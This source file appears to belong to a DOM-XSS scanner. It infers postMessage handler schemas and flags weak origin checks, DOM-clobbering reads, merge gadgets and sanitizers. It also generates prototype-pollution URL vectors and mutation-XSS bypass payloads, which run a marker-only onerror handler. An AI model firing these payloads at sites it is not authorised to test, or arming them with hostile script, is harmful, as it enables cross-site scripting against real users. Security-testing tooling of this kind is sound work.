/**
 * dom-engine.js — deep DOM analysis helpers (pure, unit-testable).
 *
 * Static inference that feeds the Chromium runtime engine in
 * browser-verify.js:
 *   - postMessage schema inference (properties the handler actually
 *     reads, type/action discriminators, JSON/array expectations) so
 *     fuzz variants match the handler instead of guessing shapes;
 *   - origin-validation classification (strict equality/allowlist vs
 *     bypassable substring/includes/endsWith/unanchored regex);
 *   - deep DOM-clobbering candidates (nested a.b.c config reads);
 *   - prototype-pollution vectors + merge-gadget detection;
 *   - sanitizer / framework sink detection (DOMPurify config,
 *     Trusted Types, React/Vue/Angular/jQuery);
 *   - mXSS namespace-confusion fixtures (flag-only).
 * Nothing here claims a vulnerability: CONFIRMED still requires flag
 * execution observed in Chromium.
 */

const IDENT = '[A-Za-z_$][\\w$]*';

/* ---------------- postMessage schema inference ---------------- */

export function classifyOriginValidation(code) {
  const text = String(code ?? '');
  const hasListener = /addEventListener\s*\(\s*['"]message['"]|onmessage\s*=/.test(text);
  if (!hasListener) return { hasListener: false, classification: 'no-listener', checks: [] };
  const checks = [];
  if (new RegExp(`(?:event|e|msg|message)\\.origin\\s*(?:===|!==|==|!=)\\s*['"]https?:\\/\\/[^'"]+['"]`).test(text)
    || /['"]https?:\/\/[^'"]+['"]\s*(?:===|!==)\s*(?:event|e|msg|message)\.origin/.test(text)) {
    checks.push({ type: 'strict-equality', strength: 'strong' });
  }
  if (/(?:allowedOrigins|allowlist|trustedOrigins|ALLOWED_ORIGINS|allowedOrigin)\b[^;]{0,160}\.(?:includes|has)\s*\(\s*(?:event|e|msg|message)\.origin\s*\)/.test(text)
    || /new\s+Set\s*\([^)]*https?:\/\/[^)]*\)[^;]{0,120}\.has\s*\(\s*(?:event|e|msg|message)\.origin\s*\)/.test(text)) {
    checks.push({ type: 'allowlist', strength: 'strong' });
  }
  // Weak: attacker origin can contain / end with the trusted string
  // (https://trusted.example.evil.test, https://eviltrusted.example).
  for (const m of text.matchAll(/(?:event|e|msg|message)\.origin\s*\.\s*(includes|indexOf|startsWith|endsWith|match|search)\s*\(/g)) {
    checks.push({ type: `substring-${m[1]}`, strength: 'weak' });
  }
  if (/\.test\s*\(\s*(?:event|e|msg|message)\.origin\s*\)/.test(text)
    && !/\/\^https\?:\\\/\\\//.test(text)) {
    checks.push({ type: 'regex-unanchored', strength: 'weak' });
  }
  if (/(?:event|e|msg|message)\.origin\s*(?:===|!==)\s*['"]\*['"]/.test(text)) {
    checks.push({ type: 'wildcard', strength: 'none' });
  }
  const strong = checks.some((c) => c.strength === 'strong');
  const weak = checks.some((c) => c.strength === 'weak');
  return {
    hasListener: true,
    classification: strong ? 'strict' : weak ? 'weak' : 'none',
    checks,
  };
}

export function inferPostMessageSchema(code) {
  const text = String(code ?? '');
  const origin = classifyOriginValidation(text);
  // Handler event parameter names: addEventListener('message', (e) => …),
  // function onMsg(event) referenced, window.onmessage = (msg) => …
  const eventVars = new Set(['event', 'e', 'msg', 'message', 'evt']);
  for (const m of text.matchAll(/addEventListener\s*\(\s*['"]message['"]\s*,\s*(?:async\s*)?\(?\s*([A-Za-z_$][\w$]*)/g)) eventVars.add(m[1]);
  for (const m of text.matchAll(/onmessage\s*=\s*(?:async\s*)?\(?\s*([A-Za-z_$][\w$]*)/g)) eventVars.add(m[1]);
  const evAlt = [...eventVars].join('|');
  // Data aliases: const d = e.data; let payload = event.data;
  const aliases = new Set();
  for (const m of text.matchAll(new RegExp(`(?:const|let|var)\\s+(${IDENT})\\s*=\\s*(?:${evAlt})\\.data\\b`, 'g'))) aliases.add(m[1]);
  const properties = new Set();
  const addPath = (path) => {
    const clean = path.split('.').filter((p) => p && !/^(origin|source|ports|data)$/.test(p));
    if (clean.length && clean.length <= 4) properties.add(clean.join('.'));
  };
  // e.data.a.b.c reads
  for (const m of text.matchAll(new RegExp(`\\b(?:${evAlt})\\.data((?:\\.${IDENT})+)`, 'g'))) addPath(m[1].slice(1));
  for (const alias of aliases) {
    for (const m of text.matchAll(new RegExp(`\\b${alias}((?:\\.${IDENT})+)`, 'g'))) addPath(m[1].slice(1));
  }
  // Destructuring: const { type, payload: body } = e.data;
  for (const m of text.matchAll(new RegExp(`\\{([^}]{1,200})\\}\\s*=\\s*(?:${evAlt})\\.data\\b`, 'g'))) {
    for (const part of m[1].split(',')) {
      const name = part.split(':')[0].trim().replace(/^\.\.\./, '');
      if (new RegExp(`^${IDENT}$`).test(name)) addPath(name);
    }
  }
  // Discriminators: e.data.type === 'render', switch (d.action) case 'x',
  // ['a','b'].includes(e.data.type)
  const discriminators = {};
  const discRe = new RegExp(
    `(?:(?:${evAlt})\\.data|${[...aliases].join('|') || '∅'})\\.(${IDENT})\\s*(?:===|==)\\s*['"]([^'"]{1,60})['"]`, 'g');
  for (const m of text.matchAll(discRe)) (discriminators[m[1]] ??= []).push(m[2]);
  for (const m of text.matchAll(new RegExp(`switch\\s*\\(\\s*(?:(?:${evAlt})\\.data|${[...aliases].join('|') || '∅'})\\.(${IDENT})\\s*\\)\\s*\\{([\\s\\S]{0,600}?)\\}`, 'g'))) {
    for (const c of m[2].matchAll(/case\s+['"]([^'"]{1,60})['"]/g)) (discriminators[m[1]] ??= []).push(c[1]);
  }
  for (const m of text.matchAll(new RegExp(`\\[([^\\]]{1,200})\\]\\.includes\\s*\\(\\s*(?:(?:${evAlt})\\.data|${[...aliases].join('|') || '∅'})\\.(${IDENT})\\s*\\)`, 'g'))) {
    for (const v of m[1].matchAll(/['"]([^'"]{1,60})['"]/g)) (discriminators[m[2]] ??= []).push(v[1]);
  }
  for (const k of Object.keys(discriminators)) {
    discriminators[k] = [...new Set(discriminators[k])].slice(0, 6);
    properties.add(k);
  }
  return {
    hasListener: origin.hasListener,
    properties: [...properties].slice(0, 24),
    discriminators,
    expectsJson: new RegExp(`JSON\\.parse\\s*\\(\\s*(?:${evAlt})\\.data`).test(text),
    expectsArray: new RegExp(`Array\\.isArray\\s*\\(\\s*(?:${evAlt})\\.data|(?:${evAlt})\\.data\\s*\\[\\s*\\d`).test(text),
    origin,
  };
}

function setPath(obj, path, value) {
  const parts = path.split('.');
  let cur = obj;
  parts.forEach((part, i) => {
    if (i === parts.length - 1) cur[part] = value;
    else cur = cur[part] && typeof cur[part] === 'object' ? cur[part] : (cur[part] = {});
  });
  return obj;
}

/** Message variants conforming to the inferred schema first, then the
 *  generic shapes. Every leaf that is not a discriminator carries the
 *  inert probe, so whichever property the handler sinks, it fires. */
export function postMessageVariants(schema, probe, cap = 14) {
  const variants = [];
  const seen = new Set();
  const push = (label, value) => {
    const key = JSON.stringify(value);
    if (!seen.has(key) && variants.length < cap) { seen.add(key); variants.push({ label, value }); }
  };
  const discFields = new Set(Object.keys(schema?.discriminators ?? {}));
  const build = (discValue = null) => {
    const obj = {};
    for (const prop of schema?.properties ?? []) {
      if (discFields.has(prop)) continue;
      setPath(obj, prop, probe);
    }
    for (const [field, values] of Object.entries(schema?.discriminators ?? {})) {
      setPath(obj, field, discValue ?? values[0]);
    }
    if (!Object.keys(obj).length) obj.html = probe;
    return obj;
  };
  if (schema?.hasListener || (schema?.properties ?? []).length) {
    push('schema-object', build());
    push('schema-json-string', JSON.stringify(build()));
    push('schema-array', [build()]);
    push('schema-nested', { data: build(), payload: build(), message: build() });
    for (const values of Object.values(schema?.discriminators ?? {})) {
      for (const v of values.slice(1, 4)) push(`schema-disc-${v}`, build(v));
    }
  }
  push('string', probe);
  push('object-html', { html: probe });
  push('object-data', { data: probe });
  push('object-type-payload', { type: 'xss', payload: probe });
  push('array', [probe]);
  push('object-message', { message: probe });
  push('json-string', JSON.stringify({ html: probe, payload: probe }));
  return variants;
}

/* ---------------- deep DOM clobbering ---------------- */

const CLOBBER_SKIP = new Set(['location', 'document', 'window', 'navigator', 'history', 'console',
  'event', 'name', 'length', 'status', 'top', 'parent', 'self', 'frames', 'closed', 'opener',
  'origin', 'innerHTML', 'outerHTML', 'body', 'head', 'title', 'cookie', 'referrer', 'domain',
  'URL', 'addEventListener', 'getElementById', 'querySelector', 'querySelectorAll',
  'createElement', 'write', 'writeln', 'localStorage', 'sessionStorage', 'fetch', 'alert',
  'undefined', 'NaN', 'globalThis', 'this', 'Math', 'JSON', 'Object', 'Array', 'String',
  'Number', 'Boolean', 'Promise', 'setTimeout', 'setInterval', 'encodeURIComponent',
  'decodeURIComponent', 'URLSearchParams', 'DOMPurify', 'jQuery', 'React', 'Vue', 'angular']);
const SINK_LEAF = /^(html|value|url|src|href|content|template|markup|body|text|code|script|redirect|target|action)$/i;

/** Nested config/global reads a named element can shadow:
 *  window.cfg.html.value, document.app.settings.template, bare
 *  settings.banner.html into a sink. Declared const/let/var/function/
 *  class names cannot be clobbered and are excluded. */
export function clobberCandidatesDeep(code, cap = 8) {
  const text = String(code ?? '');
  const declared = new Set();
  for (const m of text.matchAll(new RegExp(`(?:const|let|var|function|class)\\s+(${IDENT})`, 'g'))) declared.add(m[1]);
  const found = new Map();
  const add = (root, parts) => {
    if (!parts.length || CLOBBER_SKIP.has(parts[0]) || declared.has(parts[0])) return;
    if (parts[1] === 'data' || parts[0] === 'e' || parts[0] === 'evt') return; // event.data reads
    if (parts.some((p) => CLOBBER_SKIP.has(p) && p !== parts[0])) return;
    const path = parts.join('.');
    if (!found.has(path)) found.set(path, { path, root, parts });
  };
  // window.a.b.c / document.a.b.c reads (any depth >= 1)
  for (const m of text.matchAll(new RegExp(`\\b(window|document)((?:\\.${IDENT})+)`, 'g'))) {
    add(m[1], m[2].slice(1).split('.'));
  }
  // Bare a.b.c where the leaf is sink-shaped or the path feeds a sink.
  for (const m of text.matchAll(new RegExp(`\\b(${IDENT}(?:\\.${IDENT}){1,3})\\b`, 'g'))) {
    const parts = m[1].split('.');
    if (SINK_LEAF.test(parts[parts.length - 1])) add('bare', parts);
  }
  for (const m of text.matchAll(new RegExp(
    `(?:innerHTML|outerHTML|insertAdjacentHTML|document\\.write|\\.html\\s*\\()\\s*(?:\\(|\\+=|=)?\\s*(?:window\\.|document\\.)?(${IDENT}(?:\\.${IDENT})*)`, 'g'))) {
    add('sink', m[1].split('.'));
  }
  // Deepest / sink-leaf paths first: they are the exploitable reads.
  return [...found.values()]
    .sort((a, b) => (SINK_LEAF.test(b.parts.at(-1)) - SINK_LEAF.test(a.parts.at(-1)))
      || b.parts.length - a.parts.length)
    .slice(0, cap);
}

/* ---------------- prototype pollution ---------------- */

export function detectMergeGadgets(code) {
  const text = String(code ?? '');
  const gadgets = [];
  if (/_\.(?:merge|defaultsDeep|mergeWith)\s*\(|lodash[^\n]{0,40}merge/.test(text)) gadgets.push('lodash-merge');
  if (/\$\.extend\s*\(\s*true/.test(text)) gadgets.push('jquery-extend-deep');
  if (/Object\.assign\s*\(/.test(text)) gadgets.push('object-assign');
  if (/function\s+\w*[Mm]erge\w*\s*\([^)]*\)\s*\{[\s\S]{0,400}?for\s*\(\s*(?:const|let|var)?\s*\w+\s+in\s/.test(text)
    || /deepMerge|mergeDeep|extendDeep/.test(text)) gadgets.push('custom-deep-merge');
  if (/JSON\.parse\s*\([^)]*(?:location|search|hash|query)/.test(text)) gadgets.push('json-from-url');
  if (/new\s+URLSearchParams/.test(text) && /\[(?:__proto__|constructor)\]|\.split\s*\(\s*['"]\[['"]\s*\)|replace\s*\([^)]*\\\]/ .test(text)) {
    gadgets.push('bracket-query-parser');
  }
  return gadgets;
}

/** Pollution vectors: query bracket/dot, hash, JSON-in-query. The probe
 *  value is the flag fixture; key name is unique per run via marker. */
export function pollutionVectors(rawUrl, probe, key = 'xssMarker') {
  const mk = (label, apply) => {
    const u = new URL(rawUrl); apply(u);
    return { label, url: u.href };
  };
  const jsonPayload = JSON.stringify({ ['__proto__']: { [key]: probe } });
  return [
    mk('query __proto__[k]', (u) => u.searchParams.set(`__proto__[${key}]`, probe)),
    mk('query constructor[prototype][k]', (u) => u.searchParams.set(`constructor[prototype][${key}]`, probe)),
    mk('query __proto__.k', (u) => u.searchParams.set(`__proto__.${key}`, probe)),
    mk('query constructor.prototype.k', (u) => u.searchParams.set(`constructor.prototype.${key}`, probe)),
    mk('hash __proto__[k]', (u) => { u.hash = `__proto__[${key}]=${encodeURIComponent(probe)}`; }),
    mk('hash json __proto__', (u) => { u.hash = encodeURIComponent(jsonPayload); }),
    mk('query json __proto__', (u) => u.searchParams.set('config', jsonPayload)),
    mk('query a[__proto__][k]', (u) => u.searchParams.set(`a[__proto__][${key}]`, probe)),
  ];
}

/* ---------------- sanitizer / framework ---------------- */

export function detectSanitizerFramework(code) {
  const text = String(code ?? '');
  const sanitizers = [];
  if (/DOMPurify\.sanitize\s*\(/.test(text)) {
    const cfg = text.match(/DOMPurify\.sanitize\s*\([^)]*\{([^}]{0,300})\}/)?.[1] ?? '';
    sanitizers.push({
      name: 'DOMPurify',
      config: cfg.replace(/\s+/g, ' ').trim().slice(0, 160) || 'default',
      risky: /ADD_TAGS|ADD_ATTR|ALLOWED_TAGS|ALLOWED_ATTR|FORCE_BODY|RETURN_DOM/.test(cfg),
    });
  }
  if (/sanitizeHtml\s*\(|sanitize-html/.test(text)) sanitizers.push({ name: 'sanitize-html', config: 'detected', risky: /allowedTags|allowedAttributes/.test(text) });
  if (/trustedTypes\.createPolicy\s*\(/.test(text)) {
    sanitizers.push({
      name: 'Trusted Types',
      config: /createHTML\s*:\s*\(?\s*\w*\s*\)?\s*=>\s*\w+\s*[,}]/.test(text) ? 'identity-policy (no sanitization)' : 'policy present',
      risky: /createHTML\s*:\s*\(?\s*(\w+)\s*\)?\s*=>\s*\1\s*[,}]/.test(text),
    });
  }
  if (/\bhe\.encode|escapeHtml|escapeHTML|_\.escape/.test(text)) sanitizers.push({ name: 'escape-helper', config: 'detected', risky: false });
  const frameworks = [];
  if (/dangerouslySetInnerHTML/.test(text)) frameworks.push({ name: 'React', sink: 'dangerouslySetInnerHTML' });
  if (/\bv-html\s*=/.test(text)) frameworks.push({ name: 'Vue', sink: 'v-html' });
  if (/bypassSecurityTrust\w*\s*\(|\[innerHTML\]\s*=/.test(text)) frameworks.push({ name: 'Angular', sink: 'bypassSecurityTrust/[innerHTML]' });
  if (/\$\([^)]*\)\.(?:html|append|prepend|after|before)\s*\(|jQuery/.test(text)) frameworks.push({ name: 'jQuery', sink: '.html()/.append()' });
  return { sanitizers, frameworks };
}

/** mXSS namespace-confusion fixtures: markup that a sanitizer parses in
 *  one namespace/context and the browser re-parses as active HTML.
 *  Flag-only; CONFIRMED requires execution after sanitizer round-trip. */
export function mxssFixtures(marker) {
  const flag = `window.__xssExec=(window.__xssExec||[]);window.__xssExec.push('${marker}')`;
  const img = `<img src=x onerror="${flag}">`;
  return [
    { context: 'mxss-math-mtext', probe: `<math><mtext><table><mglyph><style><!--</style>${img}` },
    { context: 'mxss-svg-style', probe: `<svg><style><img src=x onerror="${flag}">` },
    { context: 'mxss-form-math', probe: `<form><math><mtext></form><form><mglyph><style></math>${img}` },
    { context: 'mxss-noscript', probe: `<noscript><p title="</noscript>${img}">` },
    { context: 'mxss-template', probe: `<template>${img}</template>` },
    { context: 'mxss-svg-foreignobject', probe: `<svg><foreignObject>${img}</foreignObject></svg>` },
    { context: 'mxss-math-annotation', probe: `<math><annotation-xml encoding="text/html">${img}</annotation-xml></math>` },
    { context: 'mxss-nesting-depth', probe: `${'<div>'.repeat(30)}<math><mtext>${img}${'</div>'.repeat(30)}` },
    { context: 'mxss-title-textarea', probe: `<title><a title="</title>${img}">` },
    { context: 'mxss-select-style', probe: `<select><style><img src=x onerror="${flag}"></style></select>` },
  ];
}

/** Static DOM surface summary for coverage: sources, sinks, sanitizers,
 *  frameworks, merge gadgets, postMessage schema. */
export function domSurface(code) {
  const text = String(code ?? '');
  const sources = [];
  const sourceDefs = [
    ['location.hash', /location\.hash/], ['location.search', /location\.search/],
    ['location.pathname', /location\.pathname/], ['location.href', /location\.href(?!\s*=)/],
    ['document.URL', /document\.(?:URL|documentURI)/], ['document.referrer', /document\.referrer/],
    ['document.cookie', /document\.cookie(?!\s*=)/], ['window.name', /window\.name/],
    ['localStorage', /localStorage\.getItem/], ['sessionStorage', /sessionStorage\.getItem/],
    ['history.state', /history\.state/], ['postMessage', /addEventListener\s*\(\s*['"]message['"]|onmessage\s*=/],
    ['URLSearchParams', /URLSearchParams|searchParams\.get/],
  ];
  for (const [name, re] of sourceDefs) if (re.test(text)) sources.push(name);
  const sinks = [];
  const sinkDefs = [
    ['innerHTML', /\.innerHTML\s*\+?=/], ['outerHTML', /\.outerHTML\s*\+?=/],
    ['insertAdjacentHTML', /insertAdjacentHTML\s*\(/], ['document.write', /document\.write(?:ln)?\s*\(/],
    ['eval', /\beval\s*\(/], ['Function', /\bFunction\s*\(/],
    ['setTimeout-string', /set(?:Timeout|Interval)\s*\(\s*[^,)]*\+|set(?:Timeout|Interval)\s*\(\s*[A-Za-z_$]/],
    ['jQuery.html', /\$\([^)]*\)\.(?:html|append)\s*\(/],
    ['dangerouslySetInnerHTML', /dangerouslySetInnerHTML/], ['v-html', /\bv-html\s*=/],
    ['src/href/srcdoc', /\.(?:src|href|srcdoc)\s*=/], ['setAttribute-on*', /setAttribute\s*\(\s*['"]on/],
    ['DOMParser', /parseFromString\s*\(/], ['createContextualFragment', /createContextualFragment\s*\(/],
    ['location-assignment', /(?:window\.)?location(?:\.href)?\s*=[^=]/],
  ];
  for (const [name, re] of sinkDefs) if (re.test(text)) sinks.push(name);
  const { sanitizers, frameworks } = detectSanitizerFramework(text);
  return {
    sources, sinks, sanitizers, frameworks,
    mergeGadgets: detectMergeGadgets(text),
    postMessage: inferPostMessageSchema(text),
    clobberCandidates: clobberCandidatesDeep(text).map((c) => c.path),
    storageKeys: [...text.matchAll(/(?:localStorage|sessionStorage)\.getItem\s*\(\s*['"]([^'"]{1,60})['"]/g)].map((m) => m[1]),
  };
}
